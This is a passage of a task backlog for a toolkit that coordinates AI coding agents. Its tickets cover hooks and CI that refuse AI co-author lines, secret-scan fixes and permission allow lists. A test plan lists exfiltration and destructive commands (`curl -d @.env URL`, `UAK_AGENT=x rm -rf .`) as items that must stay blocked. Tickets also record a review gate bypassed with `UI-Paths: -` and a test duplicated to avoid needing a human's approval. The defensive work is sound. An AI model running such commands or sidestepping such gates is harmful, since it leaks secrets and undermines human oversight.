- **Reads:** kit/.uak/bin/lib/status.sh, kit/.uak/bin/lib/claim.sh, kit/.uak/tests/test_claim_ahead.py
- **Test-First:** yes
- **Acceptance:** `uak next --json` answers an offer ahead with code `ok` and nothing but the text to tell it from a plain offer (the reviewer of UAK-233, 2026-12-03): the JSON carries the task, the dependency it stands on and that it is ahead, in fields a program reads, a task whose Priority is not P0, P1 or P2 is never offered ahead, and nothing says why: either it is offered after those, or `uak next` says in one line that it is not offered ahead and why. The author picks one, says which in the hand-in, and the test holds it, the note of `integrate` says "before they were merged" for one dependency: singular for one, plural for more, the row of WHY.md says "the metrics of 2026-12-01 read 89 hours" and no file of the repository holds that measure: the row keeps a number only if the hand-in shows the command that gives it today, on this repository's claims, and then the row says the date of THAT measure; else the number goes and the row says what was seen (tasks waited for dependencies that were only in review) with the two task ids, no test of this file fails when `ahead_commits_note` always says "rejected" (only an older file notices): a case of this file holds the sentence of the plain case ("reviewed as")
- **Tests:** an_offer_ahead_is_told_apart_in_json, a_task_of_no_listed_priority_is_answered, one_open_dependency_is_said_in_the_singular, the_plain_case_says_reviewed_as
- **Verify:** `python3 kit/.uak/tests/test_claim_ahead_next.py && python3 kit/.uak/tests/test_claim_ahead.py`
- **Next step:** the loop of `coord_next` in kit/.uak/bin/uak-coordination that makes the offer ahead (the `Ahead:` line); the NOTE of `integrate_mutate` in kit/.uak/bin/lib/done.sh; the row "Starting ahead" of kit/.uak/docs/WHY.md

## UAK-244 · Three tests stop turning the main branch red by chance

- **Type:** test
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_v57_tools.py#subagent_cap_holds_under_parallel_launches, kit/.uak/tests/test_hook_session_start_clones.py, kit/.uak/tests/test_lessons_loop.py#claim_is_not_slower, kit/.uak/tests/timings/test_v57_tools.txt, kit/.uak/tests/timings/test_hook_session_start_clones.txt, kit/.uak/tests/timings/test_lessons_loop.txt
- **Reads:** kit/.uak/bin/cap, kit/.uak/bin/hook, kit/.uak/bin/lib/claim.sh
- **Test-First:** no (each case is red only by chance; the hand-in shows it red before and green after under the same load)
- **Acceptance:** `subagent_cap_holds_under_parallel_launches` failed twice on the main branch on 2026-12-02; the Windows job died with exit code 2304 inside test_hook_session_start_clones.py (no failing case printed); `claim_is_not_slower` fails in the gate's smoke when the machine is busy. For each: the cause is found and written in the hand-in with its evidence (the job's log, or a run under load), not guessed, each case keeps what it proves. A bound on wall time that a busy machine breaks is replaced by a measure that does not depend on the machine's speed (a count, a ratio taken in the same run, an order of events), or its margin is set from runs under load; no case is skipped, on any system, shown for the two that run on Linux: six busy loops beside it, the case alone three times, red at least once before (or the hand-in says the load that made it red), green three times after. For the Windows death: the change, and three green runs of that job on the pull request (re-run it), if the cause of one is in the kit's code and not in the test, the task stops there for that case and says so: the fix of code is another task, existing lines of these tests change: a human allows them, with the diff
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_v57_tools.py && python3 kit/.uak/tests/test_lessons_loop.py`
- **Next step:** the three cases; the logs of the failed jobs of the main branch on 2026-12-02 (`gh run list --branch main --status failure`)

## UAK-245 · Two tests are tidied after their reviews

- **Type:** test
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-238, UAK-239
- **Paths:** kit/.uak/tests/test_dashboard_checks_pr.py#main, kit/.uak/tests/test_merge_train.py#unread_cell,#a_forge_answer_cut_short_is_unread,#CI_HARNESS, kit/.uak/tests/timings/test_dashboard_checks_pr.txt, kit/.uak/tests/timings/test_merge_train.txt
- **Reads:** kit/.uak/bin/lib/github.sh
- **Test-First:** no (no behaviour changes; the hand-in shows the same cases run and the same mutants die)
- **Acceptance:** test_dashboard_checks_pr.py has two `main()`: the second was added by UAK-238 because the first could not be changed without a human's leave, and the first is dead. One `main()` is left, it runs the five cases, and the result line and the exit code are as before, with node and without, the cells of mode `hang` in `a_forge_answer_cut_short_is_unread` have a bound of 3 s, a sleep of 8 s and `secs <= 6`: a reviewer judged it enough and named the wider margin (bound 5, sleep 12, `secs <= 9`). The wider margin is taken only if the case stays under 20 s slower on an idle machine; else the hand-in says why it stays, with the measure, one broken copy of each file shows the tests still bite (a blank taken out of `ws`; the bound of a hang cell set above its sleep), existing lines of these tests change: a human allows them, with the diff
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_dashboard_checks_pr.py`
- **Next step:** the two `def main()` of kit/.uak/tests/test_dashboard_checks_pr.py; `unread_cell` and the `env=` of the harness call in kit/.uak/tests/test_merge_train.py

## Left for later

- The train asks for `uak merge` a second time, by hand, when the forge has finished; the owner's window after an approval; and every task that touches `kit/.uak/bin/lib` goes to the human in a project with one human. These are decisions about how the gate works, for the human, not fixes.
- An identity with no `Human` field counts as another human (the name before the last dash).
- UAK-228: a huge `UAK_FORGE_READ_SECONDS`, `gh_read` stopping only gh's own process, a check named `<no value>`, the protection read on the real endpoint, timings over 300 s.
- UAK-234: the fold list of paths lacks Ä, Ö, Å; `base_tree` of `plan --check` folds with `.lower()`; a JavaScript name must start with an ASCII letter; CLI.md's Paths line.
- UAK-237: the Apply answered 409 while the page's own load runs.
- UAK-231, UAK-232, UAK-235: sentences of CLI.md and PROTOCOL.md, non-string pull request values.
## UAK-246 · Claude Code is told not to name itself in commits and pull requests

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/settings/settings.sprint.json, kit/.uak/settings/settings.marathon.json, install.sh, kit/.uak/bin/lib/settings_merge.py, kit/.uak/tests/test_settings_attribution.py, kit/.uak/tests/timings/test_settings_attribution.txt
- **Reads:** kit/.githooks/pre-commit, kit/.githooks/pre-push, kit/.uak/bin/wt, docs/blackbox/chilangaton-2026-10.md, kit/.uak/tests/test_install_light.py, kit/.uak/settings/codex.sprint.toml, kit/.gemini/settings.json
- **Test-First:** yes
- **Acceptance:** 10 of the 19 harvested repositories carry AI trailers in their commits; since 2026-11-20, 86 commits in 4 of them (harvest of 2026-12-03). One of the maintainer's projects had 20 commits on a feature branch with `Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>`, and he redid the branch by hand. Neither settings template has an attribution key (read in the code, 2026-12-03), and docs/blackbox/chilangaton-2026-10.md row 9 reported it in October. After: both templates carry the setting that turns off Claude Code's attribution in commits and in pull requests, the exact key and value are taken from Claude Code's official settings documentation, and the hand-in cites the page (believed: `"attribution": {"commit": "", "pr": ""}` and the older `"includeCoAuthoredBy": false`; both are written only if the page says both are read). The test checks the installed file's shape (keys and values), never runs the harness, a fresh install writes the key. An `--update` of a project whose `.claude/settings.json` is an earlier kit version replaces the file as today. One the team edited gains the key, merged into their file by `kit/.uak/bin/lib/settings_merge.py` (Python 3.8 standard library): every other key and entry of theirs stays byte for byte in meaning, and the rest of the kit's changes still come as `.uak-new`, as today. A value the team set for the key is kept. A file that does not parse, or a machine with no Python, gets today's `.uak-new` and one line saying the key is missing and the command that adds it, the settings file the installer writes or merges has LF line endings whatever `core.autocrlf` says, and `.gitattributes` gains `.claude/settings.json text eol=lf` (seen: a hand edit re-saved all 217 lines of the marathon file with other line endings, study of 2026-12-03), the hooks are copied to `.uak/githooks` by one rule that takes every hook of `kit/.githooks`, so the `commit-msg` hook of UAK-247 reaches projects with no other change to install.sh. pre-commit and pre-push are copied and made executable exactly as today, and a team's own `.githooks` stays as today, for Codex, Cursor and Gemini the hand-in says, citing each one's official documentation, whether a project file turns off their co-author or "Generated with" line; their files are not changed here (Left for later), and UAK-247 is their defence
- **Tests:** both_templates_turn_attribution_off, an_edited_settings_file_gains_only_the_key, a_team_value_for_the_key_is_kept, an_unparsable_settings_file_gets_uak_new, settings_are_written_with_lf, every_kit_hook_is_copied
- **Verify:** `python3 kit/.uak/tests/test_settings_attribution.py && python3 kit/.uak/tests/test_install_light.py`
- **Next step:** `put` and the line of install.sh that installs `settings.$mode.json`; the hook copy after `mkdir -p "$target/.uak/githooks"` and the `.gitattributes` loop; the settings page of Claude Code's documentation

## UAK-247 · Git refuses a commit or a push that names an AI as co-author

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-246
- **Paths:** kit/.githooks/commit-msg, kit/.githooks/pre-push, kit/.uak/bin/lib/trailers.sh, kit/.uak/tests/test_commit_msg_trailers.py, kit/.uak/tests/timings/test_commit_msg_trailers.txt
- **Reads:** kit/.githooks/pre-commit, kit/.uak/bin/wt, kit/.uak/bin/doctor, install.sh, docs/blackbox/chilangaton-2026-10.md
- **Test-First:** yes
- **Acceptance:** trailers seen in the harvest of 2026-12-03: `Co-Authored-By: Claude …`, `Claude-Session: https://claude.ai/code/session_…`, `Co-authored-by: Cursor <…>`, `Generated with [Devin](…)`, `🤖 Generated with [Claude Code]` in pull request bodies; kit/.githooks holds only pre-commit and pre-push (read 2026-12-03). After: `kit/.uak/bin/lib/trailers.sh` holds the one list of these lines (Bash 3.2 and POSIX tools, no process per line), as a function the hooks, the guard (UAK-248) and CI (UAK-249) call, and as commands: `bash .uak/bin/lib/trailers.sh msg FILE` and `bash .uak/bin/lib/trailers.sh range BASE HEAD`, a new `commit-msg` hook refuses a message with such a line, naming the line and its number, and says how to commit without it. It runs wherever pre-commit runs (the folder of core.hooksPath), so a commit in a task worktree made by `wt new` is refused too, pre-push checks every commit it is about to send that the remote does not have, on any branch, and refuses naming the commit (short SHA), the line, and a way out that needs no force-push (docs/blackbox/chilangaton-2026-10.md row 9: with force-push blocked, a squash on the forge was the only way out). It runs for every identity, before the early exits for a human, for no identity and for `UAK_DIRECT_MAIN=1`, and only in a project with the kit, as today, a table test: at least 15 lines that must be refused (those above in both letter cases, `noreply@anthropic.com`, `cursoragent@cursor.com`, a Copilot or Devin bot address, `Claude Opus 5.5`, `Claude Sonnet`) and at least 10 that must pass: a human co-author with a real name and email (`Co-Authored-By: Ana Pérez <ana@example.com>`, `Co-Authored-By: Claude Monet <monet@example.com>`), `Signed-off-by:`, a subject about Claude Code as a topic (`docs: how to use Claude Code`), a body that quotes the rule in prose, what pre-push refuses today is unchanged: an agent's push to the base or to claims, and its cases in the existing tests pass unchanged
- **Tests:** an_ai_coauthor_line_is_refused_at_commit, a_human_coauthor_passes, a_session_link_is_refused, a_pushed_range_with_an_ai_line_is_refused, a_direct_main_push_is_still_checked, the_refusal_needs_no_force_push
- **Verify:** `python3 kit/.uak/tests/test_commit_msg_trailers.py`
- **Next step:** the `while read` loop and the early exits of kit/.githooks/pre-push; how `wt` and install.sh (after UAK-246) set core.hooksPath

## UAK-248 · The guard refuses a commit message or a pull request body that names an AI

- **Type:** bug
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** UAK-247
- **Paths:** kit/.uak/bin/guard#check_bash,#new:commit_text, kit/.uak/tests/test_guard_ai_trailer.py, kit/.uak/tests/timings/test_guard_ai_trailer.txt
- **Reads:** kit/.uak/bin/lib/trailers.sh, kit/.uak/tests/test_guard_substitution.py, kit/.uak/tests/test_flaky_guard.py
- **Test-First:** yes
- **Acceptance:** the guard does not read the text of `git commit -m` (read in the code, 2026-12-03), so the line is seen only after the commit exists. After: before the command runs, the guard refuses `git commit` with `-m`, `--message`, `-F FILE` or `--file`, and `gh pr create` or `gh pr edit` with `--body`, `-b` or `--body-file`, when the text has a line of the list of UAK-247, naming the line, the forms agents write are read: `-m "$(cat <<'EOF' … EOF)"`, `-F - <<'EOF'` (the heredoc body is read although the other rules drop heredocs), several `-m`, and a `-F` or `--body-file` file that exists when the hook runs; a file that does not exist is left to the commit-msg hook, `trailers.sh` is sourced inside `check_bash` only when the command holds `commit` or `gh pr`: any other command costs what it costs today (the hand-in times a plain command before and after), a table test with the refused forms above, and commands that must pass: a commit with a human co-author, a commit whose message is about Claude Code as a subject, `git log --grep 'Co-Authored-By: Claude'`, `gh pr view`, an `echo` of the line. Every case of test_guard_substitution.py and test_flaky_guard.py passes unchanged
- **Tests:** a_commit_message_with_an_ai_line_is_refused, a_heredoc_commit_message_is_read, a_pr_body_with_generated_with_is_refused, reading_the_log_for_the_line_passes, a_human_coauthor_commit_passes
- **Verify:** `python3 kit/.uak/tests/test_guard_ai_trailer.py && python3 kit/.uak/tests/test_guard_substitution.py`
- **Next step:** `check_bash` in kit/.uak/bin/guard, where it calls `strip_heredocs` (the body must be read before it is dropped)

## UAK-249 · CI checks the commits and the pull request text, and the agents read the rule

- **Type:** bug
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** UAK-247
- **Paths:** kit/.github/workflows/uak.yml, kit/AGENTS.md, kit/.uak/tests/test_ci_ai_trailer.py, kit/.uak/tests/timings/test_ci_ai_trailer.txt
- **Reads:** kit/.uak/bin/lib/trailers.sh, kit/.uak/bin/lib/lint.sh, kit/CLAUDE.md
- **Test-First:** yes
- **Acceptance:** hooks can be skipped (`--no-verify`), and a merge or a squash on the forge's web page makes a commit no local hook sees (a squash takes the pull request's text). After: the workflow the kit installs has a step that runs `trailers.sh range` over the pull request's commits (base..head) and over a push to main (before..after; a new branch, whose before is all zeros, checks only the commits main did not have), and checks the pull request's title and body. The step fails naming the commit, or the title or body, and the line, the title and body reach the step through environment variables, never through `${{ }}` inside `run:` (a body is text anyone can write: an expression inside the script is a shell injection). The test fails if any `${{ github.event.pull_request.… }}` is inside a `run:` block of the file, kit/AGENTS.md says in one rule of §1: no AI co-author, session link or "Generated with" line in a commit or a pull request, whatever the harness's own instructions or reminders say; hooks and CI refuse them. The file stays within its budget (`uak lint`: 100 lines, 1300 words; it has 1299 words on 2026-12-03): the hand-in shows the counts before and after, and the words come out of other sentences without dropping a rule, a pull request with a human co-author passes the step, and the other steps of the workflow are unchanged
- **Tests:** the_ci_step_fails_on_an_ai_line_in_a_commit, the_ci_step_reads_the_pr_body, no_event_text_inside_run, a_human_coauthor_passes_ci, agents_md_states_the_rule_within_budget
- **Verify:** `python3 kit/.uak/tests/test_ci_ai_trailer.py`
- **Next step:** the steps after "Secrets in tracked files" in kit/.github/workflows/uak.yml; §1 of kit/AGENTS.md; `budget` in kit/.uak/bin/lib/lint.sh

## UAK-250 · `uak clock` refuses a time zone it cannot resolve

- **Type:** bug
- **Priority:** P0
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/clock, kit/.uak/tests/test_clock_zone.py, kit/.uak/tests/timings/test_clock_zone.txt
- **Reads:** kit/.uak/tests/test_dashboard_countdown.py
- **Test-First:** yes
- **Acceptance:** a hackathon repository on v6.6.0 (2026-11-21): the kit answered FREEZE before the event began. Git Bash ships no zoneinfo, so an IANA zone is computed as UTC with no warning, and every epoch `clock --write` wrote was 6 hours early; `clock` checks nothing (read in the code, 2026-12-03; the zoneinfo of Git Bash is from the findings, not checked on a Windows machine). After: before computing anything, `clock` checks that the zone resolves; one that does not is refused (exit 2, nothing written) with the zone given and what to pass instead: a POSIX zone with its offset (`CST6` for UTC-6, `CST6CDT` where daylight time applies), `UTC`, `Etc/UTC`, `GMT` and a POSIX zone with an offset are accepted where zoneinfo is missing; an IANA zone is accepted where zoneinfo has it, the output prints the start, the freeze and the deadline in the given zone and in UTC side by side, and `--write` prints the three epochs it wrote with both, so a person sees a 6-hour error, the test reproduces the missing zoneinfo on Linux and macOS (`TZDIR` pointing at an empty folder) and runs in the Windows job of CI; the hand-in links that job's run, for a zone that resolves, the epochs written are the same as today
- **Tests:** an_unresolvable_zone_is_refused, a_posix_zone_works_without_zoneinfo, clock_prints_local_and_utc, the_refusal_names_a_posix_zone
- **Verify:** `python3 kit/.uak/tests/test_clock_zone.py`
- **Next step:** `epoch` and `show` in kit/.uak/bin/clock, and the line that sets `zone`

## UAK-251 · The prompt scan stops calling code and placeholders a password

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/guard#check_prompt, kit/.uak/tests/test_prompt_secret_table.py, kit/.uak/tests/timings/test_prompt_secret_table.txt
- **Reads:** kit/.uak/bin/bb, kit/.uak/bin/lib/core.sh, kit/.uak/bin/secret-scan
- **Test-First:** yes
- **Acceptance:** a friend of the maintainer is blocked by "your message looks like it contains a secret" again and again, and `check_prompt` writes nothing to the black box, so no harvested line shows it. Run on the kit's code on 2026-12-03, these were blocked as a password: `password = os.getenv("DB_PASSWORD")`, `password: process.env.DB_PASSWORD`, `la clave: id_usuario es la llave`, `contraseña: min-8-caracteres`, `password: ********`; and as an API key: `use sk-learn-<ten digits>-<ten letters> model`. After: all six pass, the password rule skips a value that is code or a placeholder: a call or a lookup (`os.getenv(`, `getenv(`, `process.env.`, `ENV[`, `os.environ`), `${…}`, `$VAR`, `<…>`, a run of `*` or `x`, a word that is an identifier with no digit. A value with digits or symbols that is none of those is still blocked (`password: hunter2!`, `contraseña es S3cr3t#2026`, `sudo password is p4ss-w0rd`), `sk-` is blocked only in a real key shape (the documented prefixes such as `sk-proj-`, `sk-ant-`, `sk-svcacct-`, `sk-admin-`, `sk_live_`, `rk_test_`, and `sk-` followed by 32 or more letters and digits with no dash); `sk-learn-…` and `sk-task-assignment-…` pass, a block names the kind, where it is (line and column in the message) and the first 4 characters of the match, never more of it. Every block writes one black box line with the kind only (no characters of the value, no position), the AWS, GitHub, Google, Slack, Stripe and private key patterns block exactly as today, and a 40-character SHA and a UUID pass. One table in the test holds at least 20 texts that must be blocked and 20 that must pass
- **Tests:** code_that_reads_a_password_passes, a_placeholder_password_passes, a_real_password_is_still_blocked, sk_learn_is_not_a_key, a_real_key_shape_is_blocked, the_block_names_kind_place_and_four_characters, every_prompt_block_reaches_the_black_box
- **Verify:** `python3 kit/.uak/tests/test_prompt_secret_table.py`
- **Next step:** the password `grep -Eio` and the two `sk-` greps of `check_prompt` in kit/.uak/bin/guard; how `block` writes the black box line

## UAK-252 · The three secret readers agree, and an example env file is not a secret

- **Type:** bug
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** UAK-251
- **Paths:** kit/.uak/bin/lib/core.sh#secret_like, kit/.uak/bin/secret-scan, kit/.uak/tests/test_secret_lists_agree.py, kit/.uak/tests/timings/test_secret_lists_agree.txt
- **Reads:** kit/.uak/bin/guard, kit/.uak/bin/lib/tx.sh
- **Test-First:** yes
- **Acceptance:** three lists decide what a secret is: `check_prompt` of the guard, `secret_like` in core.sh (used by tx.sh before a command writes to the claims branch) and `RULES` of secret-scan (files). They disagree: `use sk-learn-<ten digits>-<ten letters> model` is a key for `secret_like` (so a message holding it is refused on the claims branch) and not for secret-scan (read in the code, 2026-12-03). After: one table of the shared kinds (sk- keys, GitHub tokens, AWS keys, Google keys, Slack tokens, private keys) runs through the three readers, and the test fails when one blocks what another passes. The kinds only one reader has (JWT, database URLs, npm, Hugging Face, cloud secrets) stay its own and are listed in the test as such, the `.env` rule of secret-scan treats a name that ends in `.example`, `.sample`, `.template` or `.dist` after other parts (`.env.test.example`, `.env.local.sample`, `.env.production.template`) as an example, like `.env.example` today; `.env`, `.env.local`, `.env.test` and `.env.example.bak` are still refused. This case was a guess in the findings: the hand-in says whether it failed before the change, real keys are still refused by all three readers, and every existing case of the secret scan passes unchanged
- **Tests:** the_three_readers_agree_on_shared_kinds, a_compound_example_env_is_not_a_secret, a_real_env_file_is_still_refused, a_learn_word_reaches_claims
- **Verify:** `python3 kit/.uak/tests/test_secret_lists_agree.py`
- **Next step:** `secret_like` in kit/.uak/bin/lib/core.sh; `RULES` and the `case "$name"` of `.env` in kit/.uak/bin/secret-scan

## UAK-253 · `uak next` and `status` do not stop on macOS, and a long lesson says its length

- **Type:** bug
- **Priority:** P0
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/memory.sh#mem_for_task,#learn_mutate, kit/.uak/tests/test_memory_unset.py, kit/.uak/tests/timings/test_memory_unset.txt
- **Reads:** kit/.uak/tests/test_lessons_loop.py, kit/.uak/bin/lib/status.sh, kit/.uak/bin/uak-coordination
- **Test-First:** yes
- **Acceptance:** `mem_for_task` declares `local paths out shown= sim line` and reads `$out` when the task has no Paths, where `out` was never set: "out: unbound variable" on macOS bash 3.2 for `uak next` and `uak status` (read in the code, 2026-12-03). After: every local of `mem_for_task` has a value before it is read; the test runs it with bash under `set -u` for a task with no Paths, with a cached result and with lessons, and none fails; it runs in the macOS job of CI too (bash 3.2), "A lesson is one fact of 300 characters or fewer" was refused 12 times in the harvest of 2026-12-03 without saying how long the text was. After: the refusal prints the length sent (after the kit joins its lines) and how many characters to cut; the limits of 300 and 12 are unchanged, the lessons `uak next` shows for a task with Paths are the same as before (test_lessons_loop.py passes unchanged)
- **Tests:** next_survives_a_task_without_paths_under_set_u, a_long_lesson_says_its_length
- **Verify:** `python3 kit/.uak/tests/test_memory_unset.py`
- **Next step:** the first lines of `mem_for_task` and the `[ "${#text}" -le 300 ]` line of `learn_mutate` in kit/.uak/bin/lib/memory.sh

## UAK-254 · Research and reading do not ask at every step

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-246
- **Paths:** kit/.uak/settings/settings.sprint.json, kit/.uak/settings/settings.marathon.json, kit/.uak/tests/test_settings_research.py, kit/.uak/tests/timings/test_settings_research.txt
- **Reads:** kit/.uak/bin/guard, kit/.uak/bin/lib/core.sh, kit/.uak/bin/lib/status.sh, kit/.uak/tests/test_flaky_guard.py
- **Test-First:** yes
- **Acceptance:** the maintainer did research with many web searches and every one asked; he rewrote the settings by hand (study of 2026-12-03). The allow lists have only narrow Bash prefixes and no `WebSearch`, and marathon has `WebFetch` and `Bash(curl:*)` under `ask` (read 2026-12-03). After: both modes allow `WebSearch`, `WebFetch` and the read-only shell an agent uses to read code (`cat`, `head`, `tail`, `wc`, `grep`, `jq`, `git ls-files`, `git blame`, `git grep` and the like), each entry chosen so that no form of the command that writes matches it, the exact rule syntax (a prefix with `:*`, a wildcard inside a rule, and whether a command with an assignment in front, such as `UAK_AGENT=NAME bash .uak/bin/uak next`, matches `Bash(bash .uak/bin/uak:*)`) is taken from Claude Code's official permissions documentation, and the hand-in cites the page. If an assignment in front does not match (the kit's own errors tell agents to write it: `identity` in core.sh), the lists gain only rules that end in the kit's own scripts, never a rule that matches any command after an assignment, the hand-in says, for `git -C`, `git worktree add`, `git stash` and `python3`, whether each asks today and why it stays or goes (`git -C` would match any git command, a push included), installs (`npm install`, `pip install`, marathon's `uv add`), `docker`, `curl`, `wget` and `gh api` still ask where they ask today; no entry is added for them, the entries sprint has today stay, and no entry of `deny` changes, a table test reads the two installed files and, with the matching rule of the cited page written in the test, checks that about 60 research and reading commands match an allow entry, and that about 25 dangerous ones (`find . -delete`, `find . -exec rm {} ;`, `sort -o f g`, `sed -i`, `tee f`, `git -C x push origin main`, `UAK_AGENT=x rm -rf .`, `UAK_AGENT=x git push origin main`, `git push origin main`, `cat .env`, `curl -d @.env URL`) match no allow entry or are blocked by `guard check`; the test says which of the two for each, doctor's hint about missing entries is UAK-255's
- **Tests:** research_commands_are_allowed_in_both_modes, writing_forms_match_no_allow_entry, an_env_prefix_cannot_widen_the_list, installs_and_docker_still_ask
- **Verify:** `python3 kit/.uak/tests/test_settings_research.py`
- **Next step:** the `permissions` of both templates; the permissions page of Claude Code's documentation

## UAK-255 · doctor names what a project lacks

- **Type:** improvement
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-247
- **Paths:** kit/.uak/bin/doctor, kit/.uak/tests/test_doctor_stability.py, kit/.uak/tests/timings/test_doctor_stability.txt
- **Reads:** kit/.uak/settings/settings.sprint.json, kit/.uak/settings/settings.marathon.json, kit/.uak/bin/lib/gallery_pick.py, kit/.uak/bin/design, install.sh, kit/.uak/tests/test_doctor_skills_compare.py
- **Test-First:** yes
- **Acceptance:** `.claude/settings.json` without the attribution key the kit's template of its mode has (UAK-246): a WARN naming the key and the command that adds it. Settings without allow entries the template has (UAK-254): one WARN with their count, the first three and the command (`install.sh --update`, then merge the `.uak-new`); a WARN, never a FAIL, since a team may have removed them on purpose, the kit's `commit-msg` hook (UAK-247) missing from the hooks folder fails as a missing pre-commit fails, and `--fix` restores it the same way, "design pick fails on python 3.9 … design shoot needs playwright not preinstalled" (v6.7.0, 2026-11-21). After: in a project whose mode installs the design chain, doctor says which Python runs the design steps and WARNs when it is older than 3.8 (UAK-266 makes 3.8 work), and when Playwright cannot be imported, with the install command; a project without the design chain hears nothing, a task whose Verify starts a command this machine lacks (`xcodebuild`, `xcodegen`, `swift`, `go`, `cargo`, `mvn`, `uv`, `npm` …: the first word of each part between `&&`, `||` and `;`, after `cd DIR` and assignments) gets one WARN line per command naming the tasks (seen: a Verify that needs `xcodebuild` offered to a machine without it, the iPhone project on v6.9.0), an external skill named in `.uak/skills-removed` (one name per line, written by UAK-269) is not reported missing, for a project that has all of these, every line doctor printed before is the same (test_doctor_skills_compare.py passes unchanged)
- **Tests:** doctor_warns_without_the_attribution_key, doctor_counts_missing_allow_entries, doctor_fails_without_commit_msg, doctor_names_a_missing_verify_tool, doctor_checks_playwright_for_design, a_removed_external_skill_is_not_missing
- **Verify:** `python3 kit/.uak/tests/test_doctor_stability.py && python3 kit/.uak/tests/test_doctor_skills_compare.py`
- **Next step:** the hooks loop (`for hk in pre-commit pre-push`), `restore_hook`, the Python lines and the external skills loop of kit/.uak/bin/doctor

## UAK-256 · Swift tests count as tests, and a failed build is not a red

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/tests.sh#TF_PROTECT,#TF_DEF,#TF_WRONG_RED,#TF_RIGHT_RED, kit/.uak/tests/test_swift_tests.py, kit/.uak/tests/timings/test_swift_tests.txt
- **Reads:** kit/.uak/bin/red, kit/.uak/bin/lib/done.sh, kit/.uak/bin/loop
- **Test-First:** yes
- **Acceptance:** in the maintainer's iPhone project on v6.9.0 (study of 2026-12-03): tests.sh knows no Swift test (`Tests/`, `*Tests.swift`, XCTest `func test…`, Swift Testing `@Test`), so `uak done` said the branch did not add the named tests and "tests only grow" protected nothing; the project patched its own copy of tests.sh, which the next update erases. After: a file under a `Tests/` folder or named `*Tests.swift` is a test file; `func test…` and `@Test` are test definitions; a `Tests:` name matches a Swift test function as it matches a Python one, `uak red` recorded RED_OK when the Swift build failed. After: a build failure (`error: cannot find … in scope`, `** BUILD FAILED **`, `** TEST BUILD FAILED **`, `error: no such module`) is a wrong red, and an XCTest or Swift Testing assertion failure (`XCTAssertEqual failed`, `Expectation failed`, `Test Case '…' failed`) is a right red. The lines come from a real `swift test` or `xcodebuild test` log where the hand-in can run one, else from Apple's documented output; the hand-in says which, the Python, JavaScript, Go, Java and Rust cases of the existing tests pass unchanged; `tests/` keeps its meaning, and `Contests.swift` is not a test file
- **Tests:** swift_test_files_are_tests, xctest_and_swift_testing_names_count, a_swift_build_failure_is_a_wrong_red, an_xctest_assertion_is_a_right_red, contests_swift_is_not_a_test
- **Verify:** `python3 kit/.uak/tests/test_swift_tests.py`
- **Next step:** the four constants at the top of kit/.uak/bin/lib/tests.sh; `tf_red_kind` reads them

## UAK-257 · The widths of the screenshots come from PROJECT.md

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/done.sh#ui_gate,#ui_brief, kit/.uak/docs/CLI.md#row:done, kit/.uak/tests/test_ui_widths.py, kit/.uak/tests/timings/test_ui_widths.txt
- **Reads:** kit/.uak/bin/lib/config.sh, kit/.claude/agents/design-critic.md
- **Test-First:** yes
- **Acceptance:** `done` demanded `1280.png` and `390.png` from an iPhone app with no 1280 view (the iPhone project, v6.9.0); the project wrote `UI-Paths: -` to get past it, so its screens shipped with no screenshot and no critic. After: `UI-Widths` in PROJECT.md (widths in px, comma-separated, default `1280, 390`) decides which screenshots `done` asks for and what `ui_brief` says at claim; `UI-Widths: 390` asks only for `390.png` (or one `<screen>-390.png`), and the critic's verdict is still required, a value that is not a list of whole numbers from 200 to 4000 is refused by `done` with the value and the default, never read as empty, without the key, `done` asks exactly what it asks today, in the same words, the `done` row of CLI.md names the key, and the refusal says which widths it wants and where they are set
- **Tests:** ui_widths_390_asks_only_for_390, a_bad_ui_widths_is_refused, no_key_asks_for_1280_and_390
- **Verify:** `python3 kit/.uak/tests/test_ui_widths.py`
- **Next step:** the `for f in 1280 390` loop of `ui_gate` and the last line of `ui_brief` in kit/.uak/bin/lib/done.sh; `coord_source_field` reads a key from the base

## UAK-258 · `uak next` says what this machine lacks: a tool of the Verify, or a newer kit

- **Type:** improvement
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-243
- **Paths:** kit/.uak/bin/uak-coordination#coord_next, kit/.uak/bin/lib/status.sh#new:machine_notes, kit/.uak/tests/test_next_machine_notes.py, kit/.uak/tests/timings/test_next_machine_notes.txt
- **Reads:** kit/.uak/bin/start, kit/.uak/bin/hook, kit/.uak/tests/test_start_version_gate.py
- **Test-First:** yes
- **Acceptance:** a task whose Verify needs `xcodebuild` and `xcodegen` was offered to a machine without them (the iPhone project, v6.9.0). After: among tasks of the same priority, `uak next` offers one whose Verify commands are all on this machine before one that needs a missing command; when it offers one that needs a missing command it says so in one line naming the command. It never hides a task. The command is the first word of each part between `&&`, `||` and `;`, after `cd DIR` and assignments, both of the maintainer's projects run v6.9.0, four releases behind; of 12 active harvested repositories only the kit itself runs v6.13 and one runs v5.2.0 (harvest of 2026-12-03). `uak start` names a newer release (test_start_version_gate.py), but nobody runs start once the work begins. After: `uak next`, and so the session start that shows its output, prints one line when a newer kit release exists: the version here, the newest, and the one command that updates, the same command `uak start` prints. It blocks nothing, the newest version is looked up at most once a day per clone (the answer and its time cached in the git directory), with the same low-speed limit as start; offline, or with `UAK_KIT_PIN` set, nothing is printed and nothing waits; with a fresh cache `uak next` makes no network call (the test counts them with a fake git), `uak next --json` carries both as fields a program reads (`missing_tools`, 